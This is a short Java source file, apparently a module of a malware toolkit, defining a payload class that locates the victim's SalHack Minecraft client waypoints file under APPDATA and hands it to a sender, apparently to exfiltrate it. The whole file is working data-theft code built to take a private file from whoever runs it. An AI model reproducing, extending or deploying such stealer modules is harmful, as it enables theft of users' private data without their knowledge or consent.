package botutil.payload.impl;

import botutil.payload.Payload;
import botutil.payload.Sender;
import botutil.util.FileUtil;

import java.io.File;
import java.util.Optional;

public final class SalHackWaypoints implements Payload
{
    @Override
    public void execute() throws Exception
    {
        Optional<File> file = FileUtil.getFile(System.getenv("APPDATA") + "\\.minecraft\\SalHack\\Waypoints\\Waypoints.json");
        file.ifPresent(Sender::send);
    }
}
